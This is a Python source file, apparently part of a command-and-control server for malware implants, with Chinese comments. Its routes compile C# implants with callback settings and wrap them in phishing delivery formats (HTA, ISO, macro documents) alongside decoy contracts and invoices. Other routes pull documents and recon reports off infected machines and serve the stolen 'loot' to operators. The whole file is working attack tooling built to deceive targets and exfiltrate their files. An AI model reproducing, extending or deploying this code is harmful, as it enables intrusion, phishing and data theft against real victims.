# -*- coding: utf-8 -*-
"""文件与投递路由：loot / payloads / bait / deliver / share / ls / pull / push /
grab / collect / upload，以及三个实现辅助 _ls / _upload / _deliver。"""
import base64
import hashlib
import hmac
import io
import ipaddress
import json
import os
import re
import select
import shutil
import socket
import struct
import threading
import time
import urllib.parse
import zipfile

from ...common import codec
from ...common.protocol import MSG_STREAM, envelope, now_ms
from .common import (BodyError, SERVER_DIR, _classify_payload, _confine,
                     _ct_eq, _int, _jsonable, _local_ips, _payload_sizes,
                     _tag8, _txt, _v2_caps_for, _v2_command_groups, _v2_commands)


class FileRoutesMixin:
    def _route_files(self, h, method, path, qs):
        srv = self.server

        if path == "/api/loot":
            # 必须走 transfer.list_loot：它做了目录不存在判断，并把 grab 产生
            # 的子目录也列出来（带 dir=True 和文件数）。直接 os.listdir 时
            # 全新部署的 loot 目录根本不存在，控制台一打开就 500。
            from .. import transfer
            return h._send(200, {"loot": transfer.list_loot(srv)})

        # ---------------------------------------------------- loot 下载 --
        if path.startswith("/api/loot/"):
            name = urllib.parse.unquote(path[len("/api/loot/"):])
            from .. import transfer
            try:
                fp = transfer.loot_path(srv, name)
            except transfer.TransferError as exc:
                return h._send(404, {"error": str(exc)})

            if method == "DELETE":
                # 文件可能已被另一个操作员/清理脚本删掉，或正被下载占用
                # （Windows 上会 PermissionError）。删失败不该变成 500
                # 操作员看到的是「点删除没反应，还弹个红字」，而实际状态
                # 是「本来就没有了」。
                try:
                    if os.path.isdir(fp):
                        import shutil
                        shutil.rmtree(fp, ignore_errors=True)
                    else:
                        os.remove(fp)
                except FileNotFoundError:
                    pass
                except OSError as exc:
                    return h._send(400, {"error": "删除失败: %s" % exc})
                return h._send(200, {"ok": True})

            if os.path.isdir(fp) or (qs.get("zip") or ["0"])[0] in ("1", "true"):
                # 目录 / 显式要 zip：内存里打一个包再吐出去，不落临时文件
                import io
                import zipfile
                buf = io.BytesIO()
                with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
                    if os.path.isdir(fp):
                        for root, _dirs, files in os.walk(fp):
                            for f in files:
                                full = os.path.join(root, f)
                                rel = os.path.relpath(full, fp)
                                zf.write(full, rel.replace(os.sep, "/"))
                    else:
                        zf.write(fp, os.path.basename(fp))
                blob = buf.getvalue()
                fname = os.path.basename(fp.rstrip("\\/")) + ".zip"
                return h._stream(blob, fname)
            else:
                # 单文件下载走流式，理由同 /dl/：loot 包可能很大。
                if not os.path.isfile(fp):
                    return h._send(404, {"error": "文件不存在"})
                return h._stream_path(fp, os.path.basename(fp))

        # ----------------------------------------------------- 远程文件 --
        if path == "/api/ls" and method == "POST":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            return self._ls(h, body)

        # ------------------------------------------------- 已有载荷列表 --
        if path.startswith("/api/bait/"):
            bdir = os.path.join(os.path.dirname(self.cfg.path), "payloads", "_bait")
            name = os.path.basename(urllib.parse.unquote(path[len("/api/bait/"):]))
            fp = os.path.join(bdir, name)
            if method != "DELETE":
                return h._send(405, {"error": "只支持 DELETE"})
            if not name or not os.path.isfile(fp):
                return h._send(404, {"error": "诱饵不存在: %s" % name})
            try:
                os.remove(fp)
            except OSError as exc:
                return h._send(500, {"error": "删除失败: %s" % exc})
            return h._send(200, {"deleted": name})

        if path.startswith("/api/payloads/"):
            pdir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
            name = os.path.basename(urllib.parse.unquote(path[len("/api/payloads/"):]))
            fp = os.path.join(pdir, name)
            # ?purge=1：只删不传。
            #
            # 前端下载改成 fetch + Blob 之后，字节已经在页面里拿到了，
            # 此时它只需要「通知服务器删副本」。如果还复用带 body 的下载
            # 接口，就会把整份产物再传一遍（白耗一遍带宽），而且第二次
            # 传输失败还会被误判成「下载失败」。所以拆出一个纯删除动作。
            #
            # 与 ?delete=1 的区别：
            #   ?purge=1   现在就删（前端已确认拿到字节）
            #   ?delete=1  传完字节后按 grace 排期删（兼容旧的 <a download> 用法）
            if (qs.get("purge") or ["0"])[0] in ("1", "true", "yes"):
                if not name or not os.path.isfile(fp):
                    return h._send(404, {"error": "载荷不存在: %s" % name})
                self.cancel_delete(fp)
                try:
                    os.remove(fp)
                except OSError as exc:
                    return h._send(500, {"error": "删除失败: %s" % exc})
                return h._send(200, {"deleted": name})
            if not name or not os.path.isfile(fp):
                return h._send(404, {"error": "载荷不存在: %s" % name})
            ok = h._stream_path(fp, name)
            # ?delete=1：取走后在宽限期结束时删掉服务端副本。
            # 语义是「服务器只当构建机，产物不该长期留盘」。
            #
            # 不能写完 socket 立刻删。迅雷/IDM 这类下载器接管 <a download>
            # 后会自己再发一次甚至多次分段请求，首次响应写完就 unlink 的话
            # 那一轮撞 404，而服务器上文件已经没了。
            # 所以只安排删除，真正 unlink 交给 schedule_delete 的定时器，
            # 宽限期内再被取一次就重置倒计时。
            # 删的是磁盘副本，不影响 build 记录：植入体连回时校验
            # (server_pub, build_token)，与磁盘文件无关。
            #
            # ok=False 表示客户端中途断了，字节没送达。此时不排期删除：
            # 操作员手上没有产物，服务端还把它删了就是凭空消失。
            if ok and (qs.get("delete") or ["0"])[0] in ("1", "true", "yes"):
                # 夹到 5..3600 秒。裸 int() 对 ?grace=abc 会抛 ValueError
                # 冒到 dispatch 变成 500（而这是操作员手输的参数，不是
                # 服务端错误）；负数和 0 会让定时器立刻触发，等价于
                # 「文件刚发完就被删」。
                delay = _int((qs.get("grace") or ["120"])[0], 120, 5, 3600)
                self.schedule_delete(fp, delay)
            else:
                # 不带 delete 的请求说明有人还想保留它（例如列表里点下载），
                # 顺手撤掉之前排的删除任务，避免「我明明点了下载却还是没了」。
                self.cancel_delete(fp)
            return

        if path == "/api/payloads":
            pdir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
            items = []
            if os.path.isdir(pdir):
                for n in sorted(os.listdir(pdir)):
                    fp = os.path.join(pdir, n)
                    if not os.path.isfile(fp):
                        continue
                    # 操作员上传的文件（up_ 前缀）保留原扩展名，可能不是
                    # exe/pyz/apk，但既然是他自己选的载荷，就该出现在列表里。
                    if not (n.lower().endswith((".exe", ".py", ".apk"))
                            or n.lower().startswith("up_")):
                        continue
                    st = os.stat(fp)
                    meta = _classify_payload(n, st.st_size)
                    # st_mtime 是 float，某些文件系统（FAT32 / 网络盘 /
                    # 时间戳被写坏的产物）会返回 inf 或 NaN，int() 直接
                    # 抛 OverflowError / ValueError，整个 /api/payloads
                    # 变 500，下拉框空白。夹到合理区间兜住。
                    mt = st.st_mtime
                    if not (mt == mt) or mt in (float("inf"), float("-inf")):
                        mt = 0
                    items.append({"name": n, "path": fp, "size": st.st_size,
                                  "mtime": int(mt), **meta})
            # 排序：可用的在前，同组内新的在前，操作员打开下拉第一眼
            # 就该看到「能直接用的那几个」，而不是测试残留。
            items.sort(key=lambda x: (x["junk"], -x["mtime"]))
            return h._send(200, {"payloads": items, "dir": pdir})

        # --------------------------------------------------- 投递文件生成 --
        if path == "/api/deliver/kinds" and method == "GET":
            from .. import delivery
            return h._send(200, {
                "kinds": [{"kind": k, "desc": v}
                          for k, v in delivery.KINDS.items()],
                "groups": [{"title": t,
                            "items": [{"kind": k, "title": n, "hint": d}
                                      for k, n, d in items]}
                           for t, items in delivery.GROUPS],
            })

        if path == "/api/upload" and method == "POST":
            return self._upload(h, h._body())

        if path == "/api/bait" and method == "GET":
            # 诱饵真文件列表：payloads/_bait 下操作员上传的原始文档，
            # 用于 iso/zip 的诱饵目录（让包看起来像真实资料）。
            bdir = os.path.join(os.path.dirname(self.cfg.path), "payloads", "_bait")
            files = []
            if os.path.isdir(bdir):
                for n in sorted(os.listdir(bdir)):
                    fp = os.path.join(bdir, n)
                    if os.path.isfile(fp):
                        files.append({"name": n, "size": os.path.getsize(fp)})
            return h._send(200, {"files": files, "dir": bdir})

        if path == "/api/deliver" and method == "POST":
            return self._deliver(h, h._body())

        if path == "/api/share" and method == "POST":
            # 为已存在的产物补发一次性下载票据 + 一行命令。
            # 场景：载荷是之前构建的，不想重新构建（重新构建会换 build_id，
            # 已在线的会话就断了），只想再拿一个能直接跑的链接。
            body = h._body()
            name = body.get("name") or ""
            if not name:
                return h._send(400, {"error": "缺少 name"})
            base = os.path.join(os.path.dirname(self.cfg.path), "payloads")
            fp = os.path.join(base, os.path.basename(name))
            if not os.path.isfile(fp):
                # 允许只传主干名（yj_win_ol），自动补后缀。
                # 构建响应里 name 是不带后缀的，操作员拿它来换链接是
                # 最自然的用法；只认全名会回一个看起来像「文件没了」的
                # 404，实际只是少打了 .exe。
                for ext in (".exe", ".py", ".apk", ".dll", ".bin"):
                    cand = os.path.join(base, os.path.basename(name) + ext)
                    if os.path.isfile(cand):
                        fp = cand
                        name = os.path.basename(cand)
                        break
            if not os.path.isfile(fp):
                return h._send(404, {"error": "产物不存在: %s" % name})
            # ttl/uses 来自 JSON，类型不可信：前端可能传 "600"（字符串）、
            # null、甚至 "abc"。_int 会把无法解析的值回退到默认值并夹紧
            # 到合法区间，负数 ttl 会让票据签出来就是 404，超大 uses
            # 等于把链接变成永久公开下载点。
            ttl = _int(body.get("ttl"), 600, 60, 7 * 24 * 3600)
            uses = _int(body.get("uses"), 3, 1, 200)
            # 按后缀判形态。原来只区分 .py / 其他，APK 会被当成 Windows
            # 产物、套上 powershell 一行命令，在安卓上完全不可执行。
            low = name.lower()
            if low.endswith(".apk"):
                kind = "android"
            elif low.endswith(".py"):
                kind = "linux"
            else:
                kind = "windows"
            res = {"name": name, "size": os.path.getsize(fp)}
            res.update(self._attach_oneliner(h, {"path": fp}, kind,
                                             ttl=ttl, uses=uses))
            return h._send(200, _jsonable(res))

        # ----------------------------------------------------- 文件传输 --
        if path == "/api/pull" and method == "POST":
            body = h._body()
            if not body.get("session") or not body.get("path"):
                return h._send(400, {"error": "缺少 session / path"})
            from .. import transfer
            try:
                r = transfer.fetch_remote(srv, body["session"], body["path"],
                                          name=body.get("name") or None,
                                          timeout=_int(body.get("timeout"), 180, 5, 3600))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))

        if path == "/api/push" and method == "POST":
            body = h._body()
            if not body.get("session") or not body.get("remote"):
                return h._send(400, {"error": "缺少 session / remote"})
            from .. import transfer
            try:
                r = transfer.push_local(srv, body["session"],
                                        body.get("local") or "",
                                        body["remote"],
                                        timeout=_int(body.get("timeout"), 180, 5, 3600))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))

        if path == "/api/grab" and method == "POST":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            from .. import transfer
            try:
                r = transfer.grab_and_pull(
                    srv, body["session"],
                    body.get("patterns") or "*.docx;*.xlsx;*.pdf",
                    root=body.get("root") or "",
                    max_mb=_int(body.get("max_mb"), 50, 1, 2048),
                    timeout=_int(body.get("timeout"), 600, 5, 3600))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))

        if path == "/api/collect" and method == "POST":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            from .. import transfer
            try:
                r = transfer.collect_report(
                    srv, body["session"],
                    scope=body.get("scope") or "basic",
                    timeout=_int(body.get("timeout"), 300, 5, 3600),
                    save=bool(body.get("save", True)))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))

    # ---------------------------------------------------------- 文件浏览 --
    def _ls(self, h, body):
        """把植入体的 `ls` 文本回显解析成结构化条目。

        为什么不新增一个 JSON 命令：
            C# 轨（44KB 静态产物）和 APK 轨都已经实现了 ls，再让它们各
            多吐一份 JSON 就得重新编译、重新投递全部样本。服务端解析这
            4 列固定格式成本极低，兼容性最好。

        格式（三轨一致）：
            d     1048576  2026-01-02 03:04  name
            -          12  2026-01-02 03:04  name
        """
        srv = self.server
        sid = body["session"]
        path = (body.get("path") or "").strip()

        sess = srv.registry.get(sid)
        if not sess:
            return h._send(404, {"error": "会话不存在"})

        # 目标机的「当前目录」只能靠 pwd 问出来，服务端不维护它。
        # Python 轨有 _cmd_pwd，C# / APK 轨也有；万一某轨没实现，
        # 退回 "." 让目标机按自己的 CWD 解释，而不是直接报错。
        from .. import transfer
        cwd = path
        if not cwd:
            try:
                tid = srv.task(sid, "pwd", {})
                st, blob = transfer._wait_task(srv, tid, timeout=60)
                if st == 2:
                    cwd = _txt(blob).strip().splitlines()[-1].strip()
            except Exception:
                cwd = ""

        tid = srv.task(sid, "ls", {"path": cwd or "."})
        from .. import transfer
        try:
            status, blob = transfer._wait_task(srv, tid, timeout=90)
        except transfer.TransferError as exc:
            return h._send(400, {"error": str(exc)})

        text = _txt(blob)
        if status != 2:
            return h._send(400, {"error": text.strip()[:400] or "ls 失败"})

        entries = []
        for line in text.splitlines():
            line = line.rstrip()
            if not line.strip():
                continue
            # 日期列自带一个空格（"2026-01-02 03:04"），所以必须切 5 段
            # 而不是 4 段，否则时间会粘到文件名上。
            parts = line.split(None, 4)
            if len(parts) < 5:
                entries.append({"name": line.strip(), "dir": False, "size": 0,
                                "mtime": "", "raw": line})
                continue
            kind, size, date, clock, name = parts
            is_dir = kind.startswith("d")
            try:
                size_i = int(size)
            except ValueError:
                size_i = 0
            entries.append({
                "name": name.strip(),
                "dir": is_dir,
                "size": 0 if is_dir else size_i,
                "mtime": (date + " " + clock).strip(),
                "raw": line,
            })

        # 目录优先、再按名字排序，和资源管理器观感一致
        entries.sort(key=lambda e: (not e["dir"], e["name"].lower()))
        return h._send(200, {"path": cwd or ".", "entries": entries,
                             "task_id": tid, "raw": text})

    # -------------------------------------------------------- 投递文件生成 --
    # ------------------------------------------------------------ 上传 --
    def _upload(self, h, body):
        """接收操作员本机文件，落盘到服务器，供投递模块当载荷/诱饵用。

        为什么用 base64 JSON 而不是 multipart/form-data
            Handler._body() 的契约是「Content-Length + json.loads」，全站
            十几个端点都依赖它。为了一个上传接口把 _body() 改成 multipart
            解析器，风险面远大于收益（边界解析、分块、文件名编码全是坑）。
            base64 只是把线上体积放大 33%，而实际载荷在 100 KB ~ 9 MB 量级，
            浏览器 fetch 一次传完毫无压力。

        两种用途（role）
            payload  可执行载荷（exe/pyz/apk…），投递时被包进外壳
            bait     诱饵真文件（pdf/docx/xlsx/图片…），原样放进 iso/zip 的
                     诱饵目录，目标解压后看到一份真实合同/发票。
                     会自然认为整个包都是正常资料
        """
        name = os.path.basename((body.get("name") or "").strip())
        data_b64 = body.get("data") or ""
        role = (body.get("role") or "payload").lower()
        if not name or not data_b64:
            return h._send(400, {"error": "缺少 name / data"})

        try:
            blob = base64.b64decode(data_b64, validate=False)
        except Exception as exc:
            return h._send(400, {"error": "base64 解码失败: %s" % exc})
        if not blob:
            return h._send(400, {"error": "文件为空"})
        if len(blob) > 96 * 1024 * 1024:
            return h._send(413, {"error": "文件过大（上限 96 MB）"})

        root = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        os.makedirs(root, exist_ok=True)

        if role == "bait":
            dst_dir = os.path.join(root, "_bait")
        else:
            dst_dir = root
        os.makedirs(dst_dir, exist_ok=True)

        # 落盘名：保留原文件名（操作员要能认出来），前面加短前缀避免
        # 覆盖服务器上已有的构建产物，也避免同名上传互相踩。
        safe = re.sub(r"[^\w.\-()\u4e00-\u9fff ]+", "_", name)[:120]
        stored = ("up_%s_%s" % (_tag8(), safe)) if role != "bait" else safe
        dst = os.path.join(dst_dir, stored)
        with open(dst, "wb") as fh:
            fh.write(blob)

        rel = os.path.relpath(dst, root).replace("\\", "/")
        return h._send(200, {"ok": True, "name": stored, "rel": rel,
                             "role": role, "size": len(blob),
                             "path": dst})

    # ------------------------------------------------------------ 投递 --
    def _deliver(self, h, body):
        """网页端一键生成投递形态（hta/iso/docm/...）。

        与 CLI 的 `deliver` 子命令同源，都是调 delivery.deliver()。
        区别只在载荷来源：网页端要么复用 payloads 目录里已有的 exe，
        要么现场编一个 C#（3-8 秒，可接受）；Python 轨要 1-2 分钟，
        走同步 HTTP 请求会顶到浏览器超时，所以不在这里提供。
        """
        srv = self.server
        kind = (body.get("kind") or "hta").lower()

        from .. import delivery
        if kind not in delivery.KINDS:
            return h._send(400, {"error": "不支持的形态: %s" % kind,
                                 "available": sorted(delivery.KINDS)})

        out_dir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        os.makedirs(out_dir, exist_ok=True)

        # 1) 拿载荷 exe
        exe_path = (body.get("exe") or "").strip()
        built = None
        if not exe_path:
            host = (body.get("host") or "").strip()
            # 同样补默认域名。这里原本直接 400，投递面板一旦漏传 host
            # 整条路就断了，而默认域名明明是配置里现成的。
            if not host:
                host = (self.cfg.get("default_payload_host") or "").strip()
            if not host:
                return h._send(400, {"error": "要么选一个已有载荷，要么填主机地址现场编译"})
            lang = (body.get("lang") or "cs").lower()
            if lang != "cs":
                return h._send(400, {"error": "网页端现场编译只支持 cs（C# 约 3-8 秒）；"
                                              "Python 轨耗时 1-2 分钟，请用 CLI 的 deliver"})
            name = (body.get("name") or ("yj_" + os.urandom(3).hex())).strip()
            spec = {
                "name": name,
                "host": host,
                "port": _int(body.get("port"), 8443, 1, 65535),
                "transport": body.get("transport") or "tcp",
                "mode": body.get("mode") or "session",
                "sleep": _int(body.get("sleep"), 5, 1, 86400),
                "jitter": _int(body.get("jitter"), 20, 0, 90),
                "icon": "",
                "console": False,
            }
            if body.get("dns_domain"):
                spec["dns_domain"] = body["dns_domain"]
            from ..cs_builder import build_cs
            try:
                built = build_cs(srv, spec)
            except Exception as exc:
                return h._send(500, {"error": "编译载荷失败: %s" % exc})
            exe_path = built["path"]

        if exe_path:
            # 收敛到 payloads 目录：body 里的 exe 是操作员可控字符串，
            # 早期允许绝对路径直通 → 任意文件读取（把服务器任意文件
            # 打进投递包再下载回来）。见 _confine 的注释。
            confined = _confine(out_dir, exe_path)
            if confined is None:
                return h._send(400, {"error": "非法的载荷路径: %s" % exe_path})
            exe_path = confined
        if not os.path.exists(exe_path):
            return h._send(400, {"error": "载荷不存在: %s" % exe_path})

        # 2) 包成目标形态
        kw = {}
        if kind in ("iso", "img", "zip"):
            kw["vol"] = body.get("vol") or "DATA"
            kw["decoy"] = body.get("decoy") or "资料"
            kw["with_icon"] = True
            kw["kind_icon"] = body.get("icon_kind") or "folder"
            # 诱饵真文件：操作员上传到 payloads/_bait 的原件，原样塞进镜像/压缩包
            bn = (body.get("bait") or "").strip()
            if bn:
                # 同 exe：绝对路径直通等于任意文件读取。
                bp = _confine(os.path.join(out_dir, "_bait"), bn)
                if bp and os.path.isfile(bp):
                    kw["bait"] = bp
        if kind == "url" or kind == "reg":
            if body.get("unc"):
                kw["unc"] = body["unc"]
        if kind == "docm":
            if body.get("cmd"):
                kw["cmd"] = body["cmd"]
        if kind in ("hta", "htm"):
            kw["title"] = body.get("title") or body.get("display") or "文档"

        try:
            res = delivery.deliver(exe_path, out_dir, kind=kind,
                                   name=body.get("display") or None, **kw)
        except Exception as exc:
            return h._send(500, {"error": "生成失败: %s" % exc})

        res["artifact_name"] = os.path.basename(res["artifact"])
        res["payload"] = os.path.basename(exe_path)
        if built:
            res["built"] = {"name": built.get("name"), "size": built.get("size")}
        return h._send(200, _jsonable(res))
